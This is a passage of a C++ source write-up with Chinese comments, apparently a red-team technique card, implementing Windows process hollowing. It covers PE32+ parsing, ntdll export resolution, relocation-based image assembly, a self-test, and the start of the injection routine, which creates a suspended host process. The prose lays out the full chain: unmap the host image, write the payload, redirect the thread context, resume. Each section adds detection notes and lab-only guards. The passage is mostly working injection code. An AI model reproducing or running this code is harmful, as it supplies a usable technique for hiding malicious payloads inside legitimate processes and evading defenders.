    uint64_t image_base = 0;  // 首选加载基址：重定位 delta 的基准
    uint32_t size_of_image = 0, size_of_headers = 0, entry_rva = 0;  // 映像总大小、PE 头大小、入口 RVA
    uint32_t sec_align = 0, file_align = 0;  // 节对齐与文件对齐
    uint16_t subsystem = 0, characteristics = 0, num_sections = 0;  // 子系统、COFF 特征、节数量
    size_t sec_off = 0;  // 节表在文件中的起始偏移
    uint32_t import_rva = 0, import_size = 0, reloc_rva = 0, reloc_size = 0;  // 导入目录与重定位目录的 RVA/大小
    uint32_t delay_rva = 0, clr_rva = 0;  // 延迟导入目录与 CLR 头目录 RVA
    std::vector<IMAGE_SECTION_HEADER> sections;  // 按文件顺序保存的节头
};
// PE32+ 可选头关键偏移：Magic +0、AddressOfEntryPoint +0x10、ImageBase +0x18、
// SectionAlignment +0x20、FileAlignment +0x24、SizeOfImage +0x38、SizeOfHeaders +0x3C、
// Subsystem +0x44、NumberOfRvaAndSizes +0x6C、DataDirectory[16] +0x70。
// parse_pe64：解析并校验 PE32+ / AMD64 非 DLL 可执行文件头，只读输入字节缓冲、不修改也不执行。
// 输入 b 与输出 p、err；返回 true 表示所有结构、范围与安全约束通过；false 时 err 给出中文原因，
// 由调用方归 E_VERIFY（退出 3）。校验顺序：DOS 头 -> NT/COFF -> 可选头 -> 数据目录 -> 节表。
bool parse_pe64(const std::vector<uint8_t>& b, PeInfo& p, std::string& err) {
    if (b.size() < 0x40 || rd16(b, 0) != 0x5A4D) { err = "missing DOS MZ"; return false; }  // 至少包含完整 DOS 头且起始为 MZ（0x5A4D）
    uint32_t lfanew = rd32(b, 0x3C); // DOS 头 +0x3C
    if (lfanew < 0x40 || lfanew > 0x1000000 || static_cast<uint64_t>(lfanew) + 136 > b.size()) {  // 拒绝落在 DOS 头内、超过 16 MiB 或 NT 头（至少 136 字节）被截断的文件
        err = "invalid e_lfanew or truncated NT headers"; return false;  // 失败原因
    }
    size_t nt = lfanew;  // NT 头起点
    if (rd32(b, nt) != 0x00004550) { err = "missing PE\\0\\0"; return false; }  // PE 签名 0x00004550（PE\0\0）
    // COFF 头偏移固定：Machine +4、NumberOfSections +6、SizeOfOptionalHeader +20、Characteristics +22。
    uint16_t machine = rd16(b, nt + 4);  // 读取 COFF Machine
    p.num_sections = rd16(b, nt + 6);  // 读取节数量
    uint16_t opt_size = rd16(b, nt + 20);  // 读取可选头大小，PE32+ 固定 0xF0
    p.characteristics = rd16(b, nt + 22);  // 读取 COFF 特征
    if (machine != IMAGE_FILE_MACHINE_AMD64 || p.num_sections == 0 || p.num_sections > 96 ||  // 拒绝非 AMD64、节数非法、非 PE32+、非可执行或 DLL
        opt_size != 0xF0 || !(p.characteristics & IMAGE_FILE_EXECUTABLE_IMAGE) ||
        (p.characteristics & IMAGE_FILE_DLL)) {
        err = "not an AMD64 PE32+ non-DLL executable, or invalid section count"; return false;  // 失败原因
    }
    // 可选头从 COFF 头（20 字节）之后开始；PE32+ Magic 必须为 0x20B。
    size_t opt = nt + 24; // COFF 头 20 字节
    if (rd16(b, opt) != IMAGE_NT_OPTIONAL_HDR64_MAGIC) { err = "optional magic != 0x20B"; return false; }  // Magic 必须为 0x20B（PE32+）
    p.entry_rva = rd32(b, opt + 0x10);  // 入口 RVA（可选头 +0x10）
    p.image_base = rd64(b, opt + 0x18);  // 首选 ImageBase（+0x18）
    p.sec_align = rd32(b, opt + 0x20);  // SectionAlignment（+0x20）
    p.file_align = rd32(b, opt + 0x24);  // FileAlignment（+0x24）
    p.size_of_image = rd32(b, opt + 0x38);  // SizeOfImage（+0x38）
    p.size_of_headers = rd32(b, opt + 0x3C);  // SizeOfHeaders（+0x3C）
    p.subsystem = rd16(b, opt + 0x44);  // Subsystem（+0x44）
    if (rd32(b, opt + 0x6C) < 16) { err = "NumberOfRvaAndSizes < 16"; return false; }  // NumberOfRvaAndSizes（+0x6C）至少 16，保证数据目录 16 项可读
    // SizeOfImage 合理性：页对齐、≥0x1000、≤64 MiB，且节对齐/文件对齐为合法 2 的幂。
    if (p.sec_align < 0x1000 || !is_pow2(p.sec_align) || p.file_align < 0x200 ||  // 节对齐 ≥0x1000 且为 2 的幂；文件对齐 0x200..0x10000 且为 2 的幂；节对齐不小于文件对齐
        p.file_align > 0x10000 || !is_pow2(p.file_align) || p.sec_align < p.file_align ||
        p.size_of_image < 0x1000 || p.size_of_image > kMaxFileBytes ||  // SizeOfImage 0x1000..64 MiB、按节对齐取整且不小于头大小
        (p.size_of_image % p.sec_align) != 0 || p.size_of_image < p.size_of_headers ||
        p.entry_rva == 0 || p.entry_rva >= p.size_of_image ||  // 入口非 0 且在映像内；子系统只接受控制台或 GUI
        (p.subsystem != IMAGE_SUBSYSTEM_WINDOWS_CUI && p.subsystem != IMAGE_SUBSYSTEM_WINDOWS_GUI)) {
        err = "implausible SizeOfImage/alignment/entry/subsystem"; return false;  // 失败原因
    }
    // 节表紧随可选头；SizeOfHeaders 必须容纳全部节表且在文件与映像范围内。
    p.sec_off = opt + opt_size;  // 节表起点 = 可选头偏移 + 可选头长度
    uint64_t hdr_end = static_cast<uint64_t>(p.sec_off) + static_cast<uint64_t>(p.num_sections) * 40;  // 节表末尾 = 节表起点 + 节数×40 字节
    if (p.size_of_headers < hdr_end || p.size_of_headers > p.size_of_image ||  // SizeOfHeaders 必须覆盖节表、不超过 SizeOfImage 与文件长度
        p.size_of_headers > b.size()) { err = "implausible SizeOfHeaders"; return false; }  // 失败原因
    // 数据目录读取 lambda：dir_rva(i) 取第 i 项 RVA，dir_sz(i) 取第 i 项大小（每项 8 字节）。
    auto dir_rva = [&](size_t i) { return rd32(b, opt + 0x70 + i * 8); };  // 数据目录 lambda：第 i 项 RVA 位于 opt+0x70+i*8
    auto dir_sz = [&](size_t i) { return rd32(b, opt + 0x70 + i * 8 + 4); };  // 第 i 项大小位于 RVA 后 4 字节
    p.import_rva = dir_rva(IMAGE_DIRECTORY_ENTRY_IMPORT);  // 导入目录（索引 1）
    p.import_size = dir_sz(IMAGE_DIRECTORY_ENTRY_IMPORT);  // 导入目录大小
    p.reloc_rva = dir_rva(IMAGE_DIRECTORY_ENTRY_BASERELOC);  // 基址重定位目录（索引 5）
    p.reloc_size = dir_sz(IMAGE_DIRECTORY_ENTRY_BASERELOC);  // 重定位目录大小
    p.delay_rva = dir_rva(IMAGE_DIRECTORY_ENTRY_DELAY_IMPORT);  // 延迟导入目录（索引 13）
    p.clr_rva = dir_rva(IMAGE_DIRECTORY_ENTRY_COM_DESCRIPTOR);  // CLR 头目录（索引 14）
    // 逐节校验：节 RVA 不与头重叠且页对齐，节跨度不越过 SizeOfImage，原始数据不越过文件末尾。
    for (size_t i = 0; i < p.num_sections; ++i) {
        IMAGE_SECTION_HEADER sh{};  // 零初始化节头结构
        std::memcpy(&sh, b.data() + p.sec_off + i * 40, sizeof(sh)); // 按值拷贝，避免未对齐访问
        uint64_t span = align_up(std::max<uint64_t>(sh.VirtualSize, sh.SizeOfRawData), p.sec_align);  // 节内存跨度：VirtualSize 与 SizeOfRawData 取大者，再按节对齐向上取整
        if (sh.VirtualAddress < p.size_of_headers || (sh.VirtualAddress % p.sec_align) != 0 ||  // 节 RVA 不得落入头区域、必须节对齐、跨度非零且不越过 SizeOfImage
            span == 0 || static_cast<uint64_t>(sh.VirtualAddress) + span > p.size_of_image ||
            (sh.SizeOfRawData > 0 && ((sh.PointerToRawData % p.file_align) != 0 ||  // 有原始数据时文件偏移必须文件对齐，且数据不越过文件长度
             static_cast<uint64_t>(sh.PointerToRawData) + sh.SizeOfRawData > b.size()))) {
            err = "section RVA/file offset out of bounds"; return false;  // 失败原因
        }
        p.sections.push_back(sh);  // 保存已校验的节头供写入与保护阶段复用
    }
    return true;
}
```
条件：见卡头前提；本段为纯内存解析，不执行 PE 代码，也不修改输入缓冲。
检测/噪声：无独立行为，随主流程（主注入流程 run_hollow、离线自检）触发；解析只读本地文件字节，不产生系统遥测事件。

### 7. 系统目录护栏、文件读取与 ntdll 导出解析

本段用 `in_protected_dir` 拒绝 Windows/System32/Program Files 下的路径，用 `load_file` 在 1 B–64 MiB 范围内一次读入完整文件，并用 `resolve_nt` 从已加载的 `ntdll.dll` 运行时取 `NtQueryInformationProcess`、`NtReadVirtualMemory`、`NtUnmapViewOfSection` 三个导出地址。护栏命中或文件不可读由调用方退出 1，`ntdll` 解析失败退出 2；所有失败均不创建子进程。

```cpp
// ProcessHollowing.cpp 第 7/11 段：系统目录护栏、文件读取与 ntdll 导出解析
// 护栏：拒绝系统目录与 Program Files 下的文件，确保操作对象只是自备测试文件。
// in_protected_dir：判断路径是否位于 Windows 目录、System32、Program Files 或 Program Files(x86) 之下。
// 输入 UTF-16 路径；返回 true 表示命中受保护目录，调用方按 E_ARG 退出 1，不读取 PE、不创建子进程。
// 比较不区分大小写，并要求路径等于目录或以反斜杠进入其子路径，避免仅前缀相同的其他目录误判；
// 目录 API 或环境变量读取失败时跳过对应项，最终由操作者确认与其余校验兜底。
bool in_protected_dir(const std::wstring& path) {
    wchar_t d[MAX_PATH + 1]{};  // 定长缓冲并清零，用于接收目录或环境变量值
    DWORD n = GetWindowsDirectoryW(d, MAX_PATH);  // 取 Windows 目录；返回字符数（不含 NUL）
    if (n > 0 && n < MAX_PATH) {  // 读取成功且未截断才比较
        std::wstring w = d;  // 转为宽字符串便于前缀与边界比较
        if (!_wcsnicmp(path.c_str(), w.c_str(), w.size()) &&  // 前缀比较不区分大小写
            (path.size() == w.size() || path[w.size()] == L'\\')) return true;  // 必须正好是目录本身，或以反斜杠进入其子目录
    }
    n = GetSystemDirectoryW(d, MAX_PATH);  // 再取 System32 目录
    if (n > 0 && n < MAX_PATH) {  // 读取成功且未截断才比较
        std::wstring s = d;  // 转为宽字符串
        if (!_wcsnicmp(path.c_str(), s.c_str(), s.size()) &&  // 前缀不区分大小写
            (path.size() == s.size() || path[s.size()] == L'\\')) return true;  // 目录边界校验
    }
    const wchar_t* vars[] = {L"ProgramFiles", L"ProgramFiles(x86)"};  // 两个 Program Files 安装目录环境变量
    for (const wchar_t* var : vars) {  // 逐个检查
        DWORD len = GetEnvironmentVariableW(var, d, MAX_PATH);  // 读取到定长缓冲；len 为字符数
        if (len > 0 && len < MAX_PATH) {  // len 有效（未截断）才比较
            std::wstring pf = d;  // 转为宽字符串
            if (!_wcsnicmp(path.c_str(), pf.c_str(), pf.size()) &&  // 前缀不区分大小写
                (path.size() == pf.size() || path[pf.size()] == L'\\')) return true;  // 目录边界校验
        }
    }
    return false;  // 三个来源都未命中
}
// load_file：把文件全部内容读入字节向量。输入宽字符路径、输出 out 与 Win32 错误码 e；
// 返回 true 表示读取成功且长度等于文件大小；false 时 e 为 GetLastError 或合成的
// ERROR_FILE_INVALID（空文件/超 64 MiB/查询大小失败）或 ERROR_READ_FAULT（读取失败或短读）。
// 调用方在 selftest/主流程中把该失败归 E_NOT_FOUND（退出 1），不继续解析或用部分内容。
bool load_file(const std::wstring& path, std::vector<uint8_t>& out, DWORD& e) {
    HANDLE h = CreateFileW(path.c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr,  // 只读打开并共享读；失败时句柄为 INVALID_HANDLE_VALUE
                           OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) { e = GetLastError(); return false; }  // 保留 Win32 错误码并返回失败
    LARGE_INTEGER sz{};  // 接收 GetFileSizeEx 输出的文件大小
    if (!GetFileSizeEx(h, &sz) || sz.QuadPart <= 0 || static_cast<uint64_t>(sz.QuadPart) > kMaxFileBytes) {  // 拒绝空文件、超过 64 MiB 或查询失败
        e = ERROR_FILE_INVALID; CloseHandle(h); return false;  // 统一错误码并关闭句柄
    }
    out.resize(static_cast<size_t>(sz.QuadPart));  // 按文件长度分配输出缓冲
    DWORD got = 0;  // 实际读取字节数
    BOOL ok = ReadFile(h, out.data(), static_cast<DWORD>(out.size()), &got, nullptr);  // 单次读取全部内容（大小已限制在 64 MiB 内）
    e = ok ? 0 : GetLastError();  // 失败取 GetLastError，成功置 0
    CloseHandle(h);  // 先关闭句柄
    if (!ok || got != out.size()) { e = ERROR_READ_FAULT; return false; }  // 失败或短读统一标记 ERROR_READ_FAULT，防止使用不完整 PE
    return true;  // 读取完整
}
// resolve_nt：从当前进程已加载的 ntdll.dll 运行时解析三个导出函数地址，避免链接 ntdll.lib。
// 输入/输出 NtApi；返回 true 表示三个导出全部解析成功；false 表示 ntdll 缺失或任一导出为空，
// 调用方按 E_INTERNAL 退出 2（此时尚未创建子进程）。
bool resolve_nt(NtApi& a) {
    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");  // ntdll 由系统加载到每个进程；不增加引用计数，无需释放
    if (!ntdll) return false;  // 模块句柄为空表示无法解析
    a.query = reinterpret_cast<FnQueryInfo>(GetProcAddress(ntdll, "NtQueryInformationProcess"));  // NtQueryInformationProcess：查询 PBI 获取 PebBaseAddress
    a.read = reinterpret_cast<FnReadMem>(GetProcAddress(ntdll, "NtReadVirtualMemory"));  // NtReadVirtualMemory：读取子进程 PEB 中的 ImageBaseAddress
    a.unmap = reinterpret_cast<FnUnmapView>(GetProcAddress(ntdll, "NtUnmapViewOfSection"));  // NtUnmapViewOfSection：解除宿主原映像映射
    return a.query && a.read && a.unmap;  // 三个函数指针都非空才算成功
}
```
条件：见卡头前提；本段另需进程可读取自备测试 PE 文件，且系统已加载 `ntdll.dll`（Windows 默认状态），路径事先已通过 UTF-8 与 260 字符校验。
检测/噪声：打开并读取测试 PE 属于本地文件访问，可被文件审计或 EDR 文件读取遥测记录；通过 `GetModuleHandleW`/`GetProcAddress` 查询 ntdll 导出在正常进程加载中普遍存在，不单独对应注入行为。

### 8. 进程守卫、节保护映射与本地映像拼装

本段定义失败清理守卫 `ProcessGuard`、PE 节特征到 `PAGE_*` 的映射 `section_protect`，以及本地映像构建与 `.reloc` 重定位 `build_image`。输入是已校验的载荷字节与目标基址，输出为按 `SizeOfImage` 零初始化并修正 `DIR64` 项后的本地映像；缺表、块结构非法、类型不支持或修正越界时返回 `false`，由调用方归 `E_VERIFY` 退出 3，守卫则在未恢复阶段终止挂起子进程并释放远程页。

```cpp
// ProcessHollowing.cpp 第 8/11 段：进程守卫、节保护映射与本地映像拼装
// 守卫：ResumeThread 之前失败时强制终止挂起子进程并释放远程页，然后关闭句柄。
// ProcessGuard：RAII 守卫，持有子进程句柄、主线程句柄与远程分配基址。
// 析构时若 hProcess 有效且 !resumed：先 TerminateProcess 终止尚未恢复的挂起子进程并最多等 5 秒回收，
// 再对已分配的 remote 调用 VirtualFreeEx(MEM_RELEASE)；最后无论成功失败都关闭 hThread 与 hProcess。
// resumed=true 表示线程已恢复，析构只关闭句柄，不再终止子进程（由等待逻辑负责）。
struct ProcessGuard {
    HANDLE hProcess = nullptr, hThread = nullptr;  // 进程句柄与主线程句柄
    PVOID remote = nullptr;  // 远程分配基址，失败时释放
    bool resumed = false;  // 是否已成功 ResumeThread
    ProcessGuard() = default;  // 默认构造为空守卫
    ProcessGuard(const ProcessGuard&) = delete;  // 禁止拷贝构造，避免句柄被重复释放
    ProcessGuard& operator=(const ProcessGuard&) = delete;  // 禁止拷贝赋值
    // ~ProcessGuard：失败路径清理 + 句柄关闭；不抛出异常。
    ~ProcessGuard() {
        if (hProcess && !resumed) {  // 仅进程有效且尚未恢复时执行失败清理
            TerminateProcess(hProcess, 1);  // 终止挂起子进程；退出码 1 只是标记
            WaitForSingleObject(hProcess, 5000);  // 最多等待 5 秒回收，避免残留挂起进程
            if (remote) VirtualFreeEx(hProcess, remote, 0, MEM_RELEASE);  // 释放 VirtualAllocEx 分配的页；MEM_RELEASE 时 dwSize 必须为 0
            emit_log("WARN", "terminate.ok", 2, "suspended child terminated on failure path");  // 记录 WARN：失败路径已终止子进程
        }
        if (hThread) CloseHandle(hThread);  // 关闭主线程句柄
        if (hProcess) CloseHandle(hProcess);  // 关闭进程句柄
    }
};
// section_protect：把 PE 节的 IMAGE_SCN_MEM_EXECUTE/READ/WRITE 特征映射为 VirtualProtectEx 保护常量。
// 输入节 Characteristics；返回 PAGE_* 常量。不可执行节绝不返回 PAGE_EXECUTE_*；仅当节同时声明
// 可写与可执行时才返回 PAGE_EXECUTE_READWRITE，其余可执行节按读/写位取对应组合。
DWORD section_protect(DWORD ch) {
    bool x = (ch & IMAGE_SCN_MEM_EXECUTE) != 0, r = (ch & IMAGE_SCN_MEM_READ) != 0,  // 取可执行、可读、可写三个内存标志位
         w = (ch & IMAGE_SCN_MEM_WRITE) != 0;
    if (!r && !w && !x) return PAGE_NOACCESS;  // 无任何访问权限
    if (x && w) return PAGE_EXECUTE_READWRITE;  // 可执行且可写
    if (x && r) return PAGE_EXECUTE_READ;  // 可执行且可读（代码节常见）
    if (x) return PAGE_EXECUTE;  // 仅可执行
    return w ? PAGE_READWRITE : PAGE_READONLY;  // 不可执行：可写为 PAGE_READWRITE，否则只读
}
// 本地拼装 PE 映像并按 .reloc 修正绝对地址；delta=0（同基址）时无需重定位。
// build_image：在本地缓冲区按 SizeOfImage 拼装载荷映像，并在目标基址与首选基址不同时应用 .reloc 重定位。
// 输入 file（已校验的载荷字节）、p（PeInfo，含 SizeOfImage/节表/重定位目录）、target（宿主原基址），
// 输出 img 与 err；返回 true 表示映像可写入；false 表示缺重定位表、块结构非法、类型不支持或修正越界，
// err 以 E_VERIFY: 开头，调用方按退出码 3 处理。所有修正发生在本地缓冲，不触碰目标进程。
bool build_image(const std::vector<uint8_t>& file, const PeInfo& p, uint64_t target,
                 std::vector<uint8_t>& img, std::string& err) {
    img.assign(p.size_of_image, 0); // 未写入的 BSS 与节间填充为零
    // 把 PE 头与各节原始数据拷入零初始化缓冲；Raw 之后的 BSS 与对齐区保持 0。
    std::memcpy(img.data(), file.data(), p.size_of_headers);
    for (const auto& sh : p.sections)
        if (sh.SizeOfRawData > 0)  // 无原始数据的节保持零填充
            std::memcpy(img.data() + sh.VirtualAddress, file.data() + sh.PointerToRawData, sh.SizeOfRawData);  // 仅拷贝 SizeOfRawData 字节
    const int64_t delta = static_cast<int64_t>(target) - static_cast<int64_t>(p.image_base);  // 重定位差值：目标基址 - 首选基址，有符号 64 位避免截断
    if (delta == 0) return true;  // 同基址无需重定位
    if (p.reloc_rva == 0 || p.reloc_size == 0 || (p.characteristics & IMAGE_FILE_RELOCS_STRIPPED)) {  // 跨基址但缺重定位表/被剥离：E_VERIFY
        err = "E_VERIFY: relocation required but table missing or stripped"; return false;
    }
    const uint64_t end = static_cast<uint64_t>(p.reloc_rva) + p.reloc_size;  // 重定位目录在映像内的结束偏移
    if (end > p.size_of_image) { err = "E_VERIFY: reloc directory outside image"; return false; }  // 目录越过 SizeOfImage 即结构非法
    // IMAGE_BASE_RELOCATION 块：VirtualAddress +0(4B)、SizeOfBlock +4(4B)，之后为 WORD 项；
    // 高 4 位类型：0=ABSOLUTE 跳过，10=DIR64 对 8 字节值加 delta；其它类型不支持。
    // 遍历每个 IMAGE_BASE_RELOCATION 块：块头 8 字节 + 每项 2 字节，按块大小前进。
    for (uint64_t off = p.reloc_rva; off + 8 <= end;) {
        uint32_t page = rd32(img, static_cast<size_t>(off));  // 本块覆盖的页 RVA
        uint32_t sz = rd32(img, static_cast<size_t>(off + 4));  // 本块总大小（含 8 字节块头）
        if (sz < 8 || (sz & 1) || off + sz > end) { err = "E_VERIFY: malformed .reloc block"; return false; }  // 块大小至少 8、必须为偶数且不越过目录末尾
        for (uint64_t e = off + 8; e + 2 <= off + sz; e += 2) {  // 块头后逐 2 字节项处理
            uint16_t entry = rd16(img, static_cast<size_t>(e));  // 读取 16 位项
            uint16_t type = static_cast<uint16_t>(entry >> 12), fix = static_cast<uint16_t>(entry & 0x0FFF);  // 高 4 位类型、低 12 位页内偏移
            if (type == IMAGE_REL_BASED_ABSOLUTE) continue;  // ABSOLUTE(0) 为对齐填充项，跳过
            uint64_t va = static_cast<uint64_t>(page) + fix;  // 修正位置 = 页 RVA + 页内偏移
            if (type != IMAGE_REL_BASED_DIR64 || va + 8 > p.size_of_image) {  // 仅支持 DIR64(10)，且 8 字节修正必须落在映像内
                err = "E_VERIFY: unsupported reloc type or out-of-range fixup"; return false;
            }
            wr64(img, static_cast<size_t>(va),  // 读出原 8 字节值，加 delta 后按小端写回本地缓冲
                 static_cast<uint64_t>(static_cast<int64_t>(rd64(img, static_cast<size_t>(va))) + delta));
        }
        off += sz;  // 前进到下一块
    }
    return true;  // 全部块处理完成即成功
}
```
条件：见卡头前提；跨基址时载荷须保留未剥离的 `IMAGE_DIRECTORY_ENTRY_BASERELOC`，且只含 `ABSOLUTE`/`DIR64` 项；目标基址由调用方从子进程 PEB 读出后传入。
检测/噪声：本地内存操作无独立系统遥测；守卫仅在失败路径执行 `TerminateProcess`、`WaitForSingleObject`、`VirtualFreeEx`，会在对应失败分支留下测试子进程终止记录，正常成功路径不触发守卫终止。

### 9. 离线自检

`run_selftest` 响应 `--selftest`，只调用 `load_file` 与 `parse_pe64` 校验宿主和载荷两个 PE 头，并输出 `selftest.begin`、样例 `selftest.log` 与 `selftest.ok`，不调用 `CreateProcessW` 或任何进程操作 API。读取文件失败返回 1，PE 头校验失败返回 3（`E_VERIFY`），全部通过返回 0。

```cpp
// ProcessHollowing.cpp 第 9/11 段：离线自检
// run_selftest：--selftest 的离线校验流程，只读文件与解析 PE 头，不调用 CreateProcessW 或任何进程 API。
// 输入：已合并的 Options（仅用 o.host/o.payload 记日志）与宿主/载荷的 UTF-16 路径 hw/pw。
// 输出：日志事件依次为 selftest.begin（INFO）、失败时的 selftest.log（ERROR，带 E_VERIFY 短码与 PE 解析原因）、
//   成功时的样例 selftest.log（INFO，bytes=92）与 selftest.ok（INFO，含 host/payload 路径）。
// 返回值：0 表示配置与两个 PE 均通过；1 表示文件读取失败（不解析）；3 表示 PE 头解析失败（E_VERIFY）。
// 本函数不修改任何进程、文件或注册表，可在未开启注入权限的隔离账户下先跑以验证配置与 PE 选择。
// 依赖：load_file（读取整文件并限制 1 B..64 MiB）与 parse_pe64（只读校验 PE32+/AMD64 头），不写文件、不解析节内容。
// 输入路径已由 merge_config 校验为 UTF-8、长度 1..260 且互不相同；本函数仍通过 load_file 检查存在、可读与大小。
// 事件字段：component=hollow，session_id/task_id 为空串，rc 取 0 或 3；msg 不含 PE 内容与哈希。
// 日志过滤由 g_log_level 控制：INFO 事件被过滤时不出现在 stderr，但返回码仍按校验结果确定。
// 与 run_hollow 的边界：本函数不调用 CreateProcessW、GetModuleHandleW、VirtualAllocEx 等任何进程或内存 API。
int run_selftest(const Options& o, const std::wstring& hw, const std::wstring& pw) {
    // 起始事件：声明处于离线自检，不触碰任何进程。
    emit_log("INFO", "selftest.begin", 0, "offline self-test started; no process touched");
    // 阶段 1：分别加载宿主与载荷文件并校验 PE32+/AMD64 头；任一失败提前返回对应退出码。
    std::vector<uint8_t> hb, pb; DWORD e = 0; PeInfo hp, pp; std::string err;
    // 宿主文件读取失败直接返回 1（e 为 Win32 错误码），本函数不另写日志。
    if (!load_file(hw, hb, e)) return 1;
    // 宿主 PE 头解析失败：进入分支写 ERROR 日志并返回 3。
    if (!parse_pe64(hb, hp, err)) {
        // selftest.log 失败事件：rc=3，err 字段为 E_VERIFY: 具体原因。
        emit_log("ERROR", "selftest.log", 3, "host PE check failed", err_code("E_VERIFY", err)); return 3;
    // 宿主 PE 校验失败返回 3（E_VERIFY）。
    }
    // 载荷文件读取失败同样直接返回 1。
    if (!load_file(pw, pb, e)) return 1;
    // 载荷 PE 头解析失败：同样写 ERROR 日志并返回 3。
    if (!parse_pe64(pb, pp, err)) {
        // 载荷失败事件同样带 E_VERIFY 原因。
        emit_log("ERROR", "selftest.log", 3, "payload PE check failed", err_code("E_VERIFY", err)); return 3;
    // 载荷 PE 校验失败同样返回 3（E_VERIFY）。
    }
    // 阶段 2：两个 PE 头均通过后输出一行固定样例日志（bytes=92 仅作演示）。
    emit_log("INFO", "selftest.log", 0, "log line format ok", "", 92);
    // 成功事件只记录输出路径与结论，不写 PE 内容或哈希。
    emit_log("INFO", "selftest.ok", 0, "config and PE headers verified: host=" + o.host + " payload=" + o.payload);
    // 两个 PE 与样例日志均通过后返回 0。
    return 0;
}
```
条件：见卡头前提；本段另需两个自备 PE 文件可读且为 AMD64 PE32+；`--selftest` 不创建子进程，可在未开启注入权限的隔离账户下运行。
检测/噪声：只产生本程序自产日志（`selftest.*`）与本地文件读取；不产生进程创建、跨进程写入、远程线程或模块加载事件。

### 10. 主注入流程 run_hollow

`run_hollow` 串联完整调用链：护栏与文件/PE 校验 → `CreateProcessW(CREATE_SUSPENDED)` → `NtQueryInformationProcess` → `NtReadVirtualMemory(PEB+0x10)` → `NtUnmapViewOfSection` → `VirtualAllocEx(原基址)` → 本地拼装/重定位 → `WriteProcessMemory` 写头与各节 → `VirtualProtectEx` 按节降权与 `FlushInstructionCache` → `GetThreadContext`/`SetThreadContext(Rcx=入口)` → `ResumeThread` → 等待并读退出码。成功返回 0；参数、PE 结构或导入/重定位限制返回 1/3，权限或运行期失败返回 2/4，等待超时或失败时显式终止本卡创建的测试子进程并返回 2。

```cpp
// ProcessHollowing.cpp 第 10/11 段：主注入流程 run_hollow
// run_hollow：Process Hollowing 主流程。输入为合并后的 Options（本函数只使用 wait_ms）与宿主/载荷的 UTF-16 路径 hw/pw。
// 成功返回 0（子进程退出码为 0）；参数/文件/PE/导入/重定位失败返回 1 或 3；
// NTSTATUS 权限类错误与 CreateProcessW/VirtualAllocEx/WriteProcessMemory 的 ERROR_ACCESS_DENIED 返回 4；
// 其余运行期失败（含超时、短写、子进程非 0 退出）返回 2。
// 所有失败先经 fail lambda 写 ERROR 日志，再由 ProcessGuard 终止尚未恢复的子进程、释放远程页并关闭句柄。
int run_hollow(const Options& o, const std::wstring& hw, const std::wstring& pw) {
    // fail lambda：统一失败出口。输入 rc、event、msg 与短码 code；写一条 ERROR 日志（err 为短码与同一 msg）并返回 rc。
    // 只负责记录与返回，资源清理由 ProcessGuard 析构完成。
    auto fail = [](int rc, const char* ev, const std::string& msg, const char* code) -> int {
        emit_log("ERROR", ev, rc, msg, err_code(code, msg)); return rc;  // err 字段为短码与同一消息；返回 rc 供调用方直接 return
    };
    if (in_protected_dir(hw) || in_protected_dir(pw))  // 护栏：拒绝系统目录/Program Files 下的宿主或载荷
        return fail(1, "fatal", "E_ARG: host_exe/payload_pe must be self-provided lab files outside system directories", "E_ARG");  // 参数错误：退出 1，短码 E_ARG
    // 护栏通过后读取两个文件并校验 PE 头；文件错误按 E_NOT_FOUND(1)，PE 结构错误按 E_VERIFY(3)。
    std::vector<uint8_t> host_file, payload_file; DWORD e = 0; std::string err;
    if (!load_file(hw, host_file, e)) return fail(1, "fatal", "host_exe not readable: " + win_err(e), "E_NOT_FOUND");  // 宿主读取失败：退出 1，短码 E_NOT_FOUND
    if (!load_file(pw, payload_file, e)) return fail(1, "fatal", "payload_pe not readable: " + win_err(e), "E_NOT_FOUND");  // 载荷读取失败：退出 1，短码 E_NOT_FOUND
    PeInfo hp, pp;  // hp 为宿主元数据（仅校验/日志），pp 为载荷元数据（后续布局依据）
    if (!parse_pe64(host_file, hp, err)) return fail(3, "fatal", "host_exe PE invalid: " + err, "E_VERIFY");  // 宿主 PE 校验失败：退出 3，短码 E_VERIFY
    if (!parse_pe64(payload_file, pp, err)) return fail(3, "fatal", "payload_pe PE invalid: " + err, "E_VERIFY");  // 载荷 PE 校验失败：退出 3，短码 E_VERIFY
    // 本卡不解析导入表，仅接受无外部导入的最小测试 PE。
    if (pp.import_rva || pp.import_size || pp.delay_rva || pp.clr_rva)  // 拒绝含导入目录、延迟导入或 CLR 头的载荷（本卡不解析导入表、不构造 IAT）
        return fail(3, "fatal", "payload has imports/delay imports/CLR header; use a minimal PE without external imports", "E_VERIFY");  // 退出 3，短码 E_VERIFY
    emit_log("INFO", "pe.payload", 0, "PE32+ AMD64 verified: size_of_image=" + hex64(pp.size_of_image) +  // 记录载荷校验摘要（SizeOfImage、节数、入口 RVA、首选基址）
             " sections=" + std::to_string(pp.num_sections) + " entry_rva=" + hex64(pp.entry_rva) +
             " preferred_base=" + hex64(pp.image_base));
    // 运行时解析 ntdll 三个导出；失败按 E_INTERNAL(2)，此时尚未创建子进程。
    NtApi api;
    if (!resolve_nt(api)) return fail(2, "fatal", "failed to resolve ntdll exports", "E_INTERNAL");  // 解析失败：退出 2，短码 E_INTERNAL

    // CREATE_SUSPENDED：PEB 已建立，主线程停在 ntdll!LdrpInitializeProcess 之前。
    std::wstring cmd = L"\"" + hw + L"\"";  // 命令行仅含带引号的宿主路径；lpApplicationName 指向宿主
    std::vector<wchar_t> mutable_cmd(cmd.begin(), cmd.end()); mutable_cmd.push_back(0);  // 拷贝为可写缓冲并补 NUL（CreateProcessW 可能改写命令行）
    STARTUPINFOW si{}; si.cb = sizeof(si); PROCESS_INFORMATION pi{};  // 仅设置 STARTUPINFO.cb；接收进程/线程句柄与 PID/TID
    // 以 CREATE_SUSPENDED 创建宿主子进程；失败按 ERROR_ACCESS_DENIED 归 E_PERM(4)，否则 E_INTERNAL(2)。
    if (!CreateProcessW(hw.c_str(), mutable_cmd.data(), nullptr, nullptr, FALSE,  // 挂起创建且不继承句柄；环境与当前目录用当前进程值
                        CREATE_SUSPENDED, nullptr, nullptr, &si, &pi)) {
        e = GetLastError();  // 保留 CreateProcessW 的 Win32 错误码
        return fail(e == ERROR_ACCESS_DENIED ? 4 : 2, "create.suspended",  // 拒绝访问归 4/E_PERM，其余归 2/E_INTERNAL
                    "CreateProcessW failed: " + win_err(e), e == ERROR_ACCESS_DENIED ? "E_PERM" : "E_INTERNAL");  // 按 rc 选择错误短码
    }
